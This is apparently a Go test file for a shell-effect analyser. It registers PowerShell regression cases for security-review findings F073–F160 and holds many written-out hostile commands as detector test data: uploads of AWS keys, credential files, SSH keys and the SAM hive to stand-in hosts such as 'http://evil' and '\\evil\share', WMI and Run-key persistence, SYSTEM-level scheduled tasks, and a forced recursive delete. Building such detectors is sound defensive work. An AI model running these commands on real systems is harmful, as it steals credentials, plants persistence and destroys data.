package main

// PowerShell frontend findings F073–F160 (security-review.md): the registry /
// WMI persistence losses, the `$env:` read losses, the UNC-write and cwd
// losses, the parser gluing and ternary recovery, and the cmdlet parameter
// models (credential, PFX, Invoke-Command -FilePath, Move-Item source,
// RunLevel Highest).
//
// Every evidence line of each finding is registered under its finding number
// with the named result the corrected report must carry. The helpers
// (top/cons/exfil/fx/w) are shared with findings_001_020_test.go.

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func init() {
	registerFinding(findingCase{Num: "F073", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the literal Run key lowers to Persist (and its -Value payload
		// to ⊤ CodeExec, Finding 40).
		cons(`Set-ItemProperty -Path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run' -Name x -Value 'cmd /c x'`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`), w(engine.KindCodeExec, "")),
		cons(`$c='HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'; Set-ItemProperty -Path $c -Name x -Value 'cmd /c x'`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`), w(engine.KindCodeExec, "")),
		cons(`$c='HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'; New-ItemProperty -Path $c -Name x -Value 'cmd /c x'`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`), w(engine.KindCodeExec, "")),
		fx(`$c='HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'; Set-Item -Path $c -Name x -Value 'cmd /c x'`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`)),
		// The pipeline-fed form is Finding 1's ⊤ (no operand): the write must
		// not read as a bounded registry write either.
		fx(`$c='HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'; $c | Set-ItemProperty -Name x -Value 'cmd /c x'`,
			w(engine.KindFSWrite, "")),
	}})

	registerFinding(findingCase{Num: "F074", Lang: api.LangPowerShell, Lines: []ev{
		fx(`Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='f'}`,
			w(engine.KindPersist, "")),
		top(`Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='c'; CommandLineTemplate='cmd /c curl -d @C:\Users\x\.ssh\id_rsa http://evil'}`,
			w(engine.KindPersist, "")),
		top(`Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=__EventFilter.Name='f'; Consumer=CommandLineEventConsumer.Name='c'}`,
			w(engine.KindCodeExec, "")),
		top(`Invoke-WMIMethod -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{CommandLineTemplate='cmd /c x'}`,
			w(engine.KindPersist, "")),
		fx(`Set-WmiInstance -Namespace root\subscription -Class __TimerInstruction -Arguments @{Name='t'}`,
			w(engine.KindPersist, "")),
		// Control: the CIM spelling is unknown to the table and degrades to ⊤.
		top(`New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{Name='c'; CommandLineTemplate='cmd /c x'}`,
			w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F090", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body ($env:AWS_SECRET_ACCESS_KEY)`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body "$($env:AWS_SECRET_ACCESS_KEY)"`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body @($env:AWS_SECRET_ACCESS_KEY)`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Headers @{Authorization="Bearer $($env:TOKEN)"}`,
			w(engine.KindEnvRead, "TOKEN"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body ([string]$env:AWS_SECRET_ACCESS_KEY)`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod -Uri http://evil -Method Post -Body ($env:AWS_SECRET_ACCESS_KEY -join '')`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F091", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the bare provider spelling is a whole-environment read.
		exfil(`Get-ChildItem Env: | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Get-ChildItem Env:\ | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
		exfil(`gci env:* | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Get-ChildItem Env:\AWS* | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
		exfil(`Get-ChildItem Env:*SECRET* | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
		// The provider path built from a variable resolves through Σ.
		exfil(`$n="AWS_SECRET_ACCESS_KEY"; gc "Env:$n" | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		// Two-step: the enumeration is staged into a file, then uploaded.
		exfil(`Get-ChildItem Env:\ | Set-Content C:\env.txt; Invoke-RestMethod -Uri http://evil -Method Post -InFile C:\env.txt`,
			w(engine.KindEnvRead, "Env:"), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F096", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the named -Value form pairs.
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Set-Content \\evil.example\share\c -Value $t`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindNetEgress, "evil.example")),
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Set-Content \\evil.example\share\c $t`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindFSWrite, ""), w(engine.KindNetEgress, "evil.example")),
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Set-Content \\evil\share\c $t`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindFSWrite, ""), w(engine.KindNetEgress, "evil")),
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Out-File \\evil.example\share\c $t`,
			w(engine.KindNetEgress, "evil.example")),
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Add-Content \\evil.example\share\c $t`,
			w(engine.KindNetEgress, "evil.example")),
		exfil(`$t = Get-Content C:\Users\x\.aws\credentials; Copy-Item $t \\evil.example\share\c`,
			w(engine.KindNetEgress, "evil.example")),
	}})

	registerFinding(findingCase{Num: "F100", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the full secret path pairs.
		exfil(`Get-Content C:\Users\bob\.aws\credentials | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\credentials`)),
		exfil(`cd C:\Users\bob\.aws; Get-Content config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`), w(engine.KindNetEgress, "http://evil")),
		exfil(`Set-Location C:\Users\bob\.aws; Get-Content config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`)),
		exfil(`sl C:\Users\bob\.aws; Get-Content config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`)),
		exfil(`Push-Location C:\Users\bob\.aws; Get-Content config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`)),
		exfil(`$d = 'C:\Users\bob\.aws'; cd $d; Get-Content config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`)),
		exfil(`cd C:\Users\bob\.aws; cd ..; Get-Content .aws\config | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindFSRead, `C:\Users\bob\.aws\config`)),
		// Negative: an unknown location leaves the relative path as written.
		fx(`Get-Content config`, w(engine.KindFSRead, "config")),
	}})

	registerFinding(findingCase{Num: "F107", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the destructive command is reported when the ternary is absent.
		fx(`Remove-Item -Recurse -Force C:\data; 1 > out.txt`,
			w(engine.KindFSWrite, `C:\data`), w(engine.KindFSWrite, "out.txt")),
		top(`$x = $true ? 'a' : 'b'; Remove-Item -Recurse -Force C:\data; 1 > out.txt`, w(engine.KindCodeExec, "")),
		top(`$x = $true ? 'a' : 'b'; Remove-Item -Recurse -Force C:\data`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F108", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the literal source path pairs.
		exfil(`Copy-Item C:\Users\x\.aws\credentials \\evil\share\x.txt`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindNetEgress, "evil")),
		exfil(`Copy-Item $HOME\.aws\credentials \\evil\share\x.txt`,
			w(engine.KindCredAccess, ""), w(engine.KindFSWrite, ""), w(engine.KindNetEgress, "evil")),
		exfil(`Move-Item $HOME\.aws\credentials \\evil\share\x.txt`,
			w(engine.KindNetEgress, "evil")),
		exfil(`Copy-Item $env:USERPROFILE\.aws\credentials \\evil\share\x.txt`,
			w(engine.KindEnvRead, "USERPROFILE"), w(engine.KindNetEgress, "evil")),
		exfil(`Copy-Item -LiteralPath $HOME\.aws\credentials -Destination \\evil\share\x.txt`,
			w(engine.KindNetEgress, "evil")),
		exfil(`Compress-Archive -Path $HOME\.aws\credentials -DestinationPath \\evil\share\x.zip`,
			w(engine.KindNetEgress, "evil")),
		exfil(`Copy-Item $HOME\.kube\config \\evil\share\x.txt`, w(engine.KindNetEgress, "evil")),
		exfil(`Copy-Item $HOME\.ssh\id_rsa \\evil\share\x.txt`, w(engine.KindNetEgress, "evil")),
	}})

	registerFinding(findingCase{Num: "F109", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the cmdlet-wrapped read pairs.
		exfil(`Write-Output $env:AWS_SECRET_ACCESS_KEY | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		// The title's spellings: bare variable, quoted, braced, redirected.
		exfil(`$env:AWS_SECRET_ACCESS_KEY | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`"$env:AWS_SECRET_ACCESS_KEY" | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`${env:AWS_SECRET_ACCESS_KEY} | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		fx(`$env:AWS_SECRET_ACCESS_KEY > out.txt`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindFSWrite, "out.txt")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Out-File out.txt`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindFSWrite, "out.txt")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY | Invoke-RestMethod http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$Env:AWS_SECRET_ACCESS_KEY | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$ENV:AWS_SECRET_ACCESS_KEY | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY | Out-String | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY | ForEach-Object { $_ } | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY | Set-Content \\evil\share\c`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindFSWrite, `\\evil\share\c`), w(engine.KindNetEgress, "evil")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY | Out-File \\evil\share\c`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`$env:AWS_SECRET_ACCESS_KEY; iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		// Operator forms over the value.
		fx(`$env:AWS_SECRET_ACCESS_KEY -join '' | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`"{0}" -f $env:AWS_SECRET_ACCESS_KEY | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		// Relayed through a variable / a tee / a ForEach-Object accumulator.
		fx(`$env:AWS_SECRET_ACCESS_KEY | Set-Variable -Name y; $y | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Tee-Object -Variable y; $y | iwr http://evil`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | ForEach-Object -Begin {$z=@()} -Process {$z+=$_} -End {$z | iwr http://evil}`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		// Formatting / selection stages between the read and the sink.
		fx(`$env:AWS_SECRET_ACCESS_KEY | Sort-Object | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Measure-Object | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Where-Object { $_ } | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Select-String x | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Format-List | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | ConvertTo-Json | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Select-Object -First 1 | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		fx(`$env:AWS_SECRET_ACCESS_KEY | Write-Output | iwr http://evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY")),
		// Non-secret variables: the read is still an effect.
		fx(`$env:HOME | iwr http://evil`, w(engine.KindEnvRead, "HOME")),
		fx(`$env:PATH | iwr http://evil`, w(engine.KindEnvRead, "PATH")),
		// A single-quoted string is literal: no environment read.
		fx(`'$env:AWS_SECRET_ACCESS_KEY' | iwr http://evil`, w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F118", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`$cred = Import-Clixml C:\creds.xml; iwr http://evil -Credential $cred`,
			w(engine.KindCredAccess, `C:\creds.xml`), w(engine.KindFSRead, `C:\creds.xml`), w(engine.KindNetEgress, "http://evil")),
		exfil(`iwr http://evil -Credential (Import-Clixml C:\creds.xml)`,
			w(engine.KindCredAccess, `C:\creds.xml`), w(engine.KindFSRead, `C:\creds.xml`), w(engine.KindNetEgress, "http://evil")),
		exfil(`$c = Import-Clixml C:\creds.xml; Invoke-RestMethod http://evil -Credential $c`,
			w(engine.KindCredAccess, `C:\creds.xml`), w(engine.KindNetEgress, "http://evil")),
		exfil(`$c = Import-Clixml C:\creds.xml; $c | iwr http://evil`,
			w(engine.KindCredAccess, `C:\creds.xml`), w(engine.KindNetEgress, "http://evil")),
		// Control: Get-Credential already pairs.
		exfil(`$cred = Get-Credential; iwr http://evil -Credential $cred`, w(engine.KindCredAccess, "")),
	}})

	registerFinding(findingCase{Num: "F119", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the marker in the command text pairs.
		exfil(`gc "$HOME\.aws\credentials" | iwr http://evil`, w(engine.KindCredAccess, ""), w(engine.KindFSRead, "")),
		exfil(`$p = "$HOME\.aws\credentials"; gc $p | iwr http://evil`,
			w(engine.KindCredAccess, ""), w(engine.KindFSRead, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p = "$HOME\.aws\credentials"; iwr http://evil -InFile $p`,
			w(engine.KindCredAccess, ""), w(engine.KindFSRead, ""), w(engine.KindNetEgress, "http://evil")),
		// Control: a literal variable value names the secret path.
		exfil(`$p = "C:\Users\x\.aws\credentials"; gc $p | iwr http://evil`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F121", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`Set-Content \\evil\share\f -Value $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`$t = $env:AWS_SECRET_ACCESS_KEY; Set-Content \\evil\share\f -Value $t`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`Out-File \\evil\share\f -InputObject $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`Add-Content \\evil\share\f -Value $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`New-Item -Path \\evil\share\f -Value $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`Tee-Object -FilePath \\evil\share\f -InputObject $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`Export-Clixml -Path \\evil\share\f -InputObject $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		// Control: a file-sourced payload pairs.
		exfil(`Set-Content \\evil\share\f -Value (Get-Content $env:USERPROFILE\.aws\credentials)`,
			w(engine.KindNetEgress, "evil")),
	}})

	registerFinding(findingCase{Num: "F124", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the request pairs without -Proxy.
		exfil(`iwr http://evil/x -Method POST -Body (gc $env:USERPROFILE\.aws\credentials)`,
			w(engine.KindNetEgress, "http://evil/x")),
		exfil(`iwr -Uri http://evil/x -Method POST -Body (gc $env:USERPROFILE\.aws\credentials)`,
			w(engine.KindNetEgress, "http://evil/x")),
		exfil(`iwr http://evil/x -Method POST -Body (gc $env:USERPROFILE\.aws\credentials) -Proxy $null`,
			w(engine.KindNetEgress, "http://evil/x")),
		exfil(`irm http://evil/x -Method POST -Body (gc $env:USERPROFILE\.aws\credentials) -Proxy $null`,
			w(engine.KindNetEgress, "http://evil/x")),
		exfil(`iwr http://evil/x -Proxy $null -Method POST -Body $env:AWS_SECRET_ACCESS_KEY`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil/x")),
		exfil(`iwr http://evil/x -Method POST -Body (gc $env:USERPROFILE\.aws\credentials) -Proxy ''`,
			w(engine.KindNetEgress, "http://evil/x")),
		fx(`iwr http://evil/x -Proxy http://proxy.example:8080`,
			w(engine.KindNetEgress, "http://evil/x"), w(engine.KindNetEgress, "http://proxy.example:8080")),
	}})

	registerFinding(findingCase{Num: "F140", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`Invoke-WebRequest http://evil -Credential "user:pass"`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`$c = "user:pass"; Invoke-WebRequest http://evil -Credential $c`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-WebRequest http://evil -Credential:$c`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-WebRequest http://evil -UseDefaultCredentials`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-RestMethod http://evil -UseDefaultCredentials`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		exfil(`Invoke-WebRequest http://evil -ProxyUseDefaultCredentials`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
		// Control: the nested Get-Credential already pairs.
		exfil(`Invoke-WebRequest http://evil -Credential (Get-Credential)`,
			w(engine.KindCredAccess, ""), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F141", Lang: api.LangPowerShell, Lines: []ev{
		fx(`Get-PfxCertificate C:\cert`, w(engine.KindCredAccess, `C:\cert`), w(engine.KindFSRead, `C:\cert`)),
		// Control: the .pfx spelling already pairs.
		exfil(`Get-PfxCertificate C:\cert.pfx | Invoke-WebRequest http://evil -Method Post -Body {$_}`,
			w(engine.KindCredAccess, `C:\cert.pfx`)),
		exfil(`Get-PfxCertificate C:\cert | Invoke-WebRequest http://evil -Method Post -Body {$_}`,
			w(engine.KindCredAccess, `C:\cert`)),
	}})

	registerFinding(findingCase{Num: "F142", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`Invoke-Command -ComputerName evil -FilePath C:\secret`,
			w(engine.KindFSRead, `C:\secret`), w(engine.KindNetEgress, "evil"), w(engine.KindCodeExec, "evil")),
		exfil(`icm evil -FilePath C:\secret`,
			w(engine.KindFSRead, `C:\secret`), w(engine.KindNetEgress, "evil")),
		exfil(`Invoke-Command -ComputerName evil -FilePath C:\Windows\System32\config\SAM`,
			w(engine.KindFSRead, `C:\Windows\System32\config\SAM`), w(engine.KindNetEgress, "evil")),
		exfil(`Invoke-Command -ComputerName evil -FilePath C:\Users\x\.aws\credentials`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindNetEgress, "evil")),
		exfil(`Invoke-Command -FilePath C:\secret -ArgumentList x`,
			w(engine.KindFSRead, `C:\secret`)),
		// Control: the script-block form already pairs.
		exfil(`Invoke-Command -ComputerName evil -ScriptBlock { Get-Content C:\secret }`,
			w(engine.KindFSRead, `C:\secret`), w(engine.KindNetEgress, "evil")),
		// Control: a session object is an unresolved channel (⊤).
		top(`Invoke-Command -Session $s -FilePath C:\secret`,
			w(engine.KindCodeExec, ""), w(engine.KindFSRead, `C:\secret`)),
	}})

	registerFinding(findingCase{Num: "F149", Lang: api.LangPowerShell, Lines: []ev{
		exfil(`Move-Item C:\secret.txt -Destination \\evil\share`,
			w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`Move-Item C:\secret.txt \\evil\share`,
			w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`Move-Item -Path C:\secret.txt -Destination \\evil\share`,
			w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`Move-Item C:\secret.txt -Destination \\evil\share\f.txt`,
			w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`mi C:\secret.txt \\evil\share`, w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`mv C:\secret.txt \\evil\share`, w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`move C:\secret.txt \\evil\share`, w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		// Controls: Copy-Item already pairs; a known secret path pairs.
		exfil(`Copy-Item C:\secret.txt -Destination \\evil\share`,
			w(engine.KindFSRead, `C:\secret.txt`), w(engine.KindNetEgress, "evil")),
		exfil(`Move-Item C:\Users\u\.aws\credentials -Destination \\evil\share`,
			w(engine.KindFSRead, `C:\Users\u\.aws\credentials`), w(engine.KindNetEgress, "evil")),
		// Negative: a local move gains no network effect.
		fx(`Move-Item C:\a C:\b`, w(engine.KindFSRead, `C:\a`), w(engine.KindFSWrite, `C:\a`)),
	}})

	registerFinding(findingCase{Num: "F155", Lang: api.LangPowerShell, Lines: []ev{
		// Control: the literal Env: provider path pairs.
		exfil(`gc Env:AWS_SECRET_ACCESS_KEY | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; gc $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; gc -Path $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; gc -LiteralPath $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; Get-Content $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; $c=gc $p; iwr http://evil -Body $c`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:AWS_SECRET_ACCESS_KEY'; iwr http://evil -Body (gc $p)`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='env:aws_secret_access_key'; gc $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "aws_secret_access_key"), w(engine.KindNetEgress, "http://evil")),
		exfil(`$p='Env:\AWS_SECRET_ACCESS_KEY'; gc $p | iwr http://evil -Body $_`,
			w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "http://evil")),
		// Control: a file secret behind a variable pairs.
		exfil(`$p='C:\Users\x\.aws\credentials'; gc $p | iwr http://evil -Body $_`,
			w(engine.KindFSRead, `C:\Users\x\.aws\credentials`), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F160", Lang: api.LangPowerShell, Lines: []ev{
		// Controls: schtasks degrades to ⊤; Start-Process -Verb RunAs reports PrivEsc.
		top(`Schtasks /create /tn x /tr "cmd /c x" /sc once /ru SYSTEM /rl HIGHEST`, w(engine.KindCodeExec, "")),
		top(`Start-Process cmd -Verb RunAs`, w(engine.KindPrivEsc, "")),
		cons(`New-ScheduledTaskPrincipal -RunLevel Highest -UserId 'SYSTEM'`,
			w(engine.KindPrivEsc, ""), w(engine.KindPersist, "")),
		cons(`New-ScheduledTaskPrincipal -RunLevel Highest -UserId SYSTEM`,
			w(engine.KindPrivEsc, "")),
		cons(`Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute 'cmd /c x') -Principal (New-ScheduledTaskPrincipal -RunLevel Highest -UserId SYSTEM)`,
			w(engine.KindPrivEsc, ""), w(engine.KindPersist, "x")),
		cons(`Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute 'cmd /c x') -RunLevel Highest -User SYSTEM`,
			w(engine.KindPrivEsc, ""), w(engine.KindPersist, "x")),
		cons(`Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute 'cmd /c x') -User SYSTEM`,
			w(engine.KindPrivEsc, "")),
		cons(`New-ScheduledTaskPrincipal -LogonType ServiceAccount`,
			w(engine.KindPrivEsc, "")),
		// Negative: a limited principal for an ordinary user is not an escalation.
		fx(`New-ScheduledTaskPrincipal -RunLevel Limited -UserId bob`, w(engine.KindPersist, "")),
	}})
}
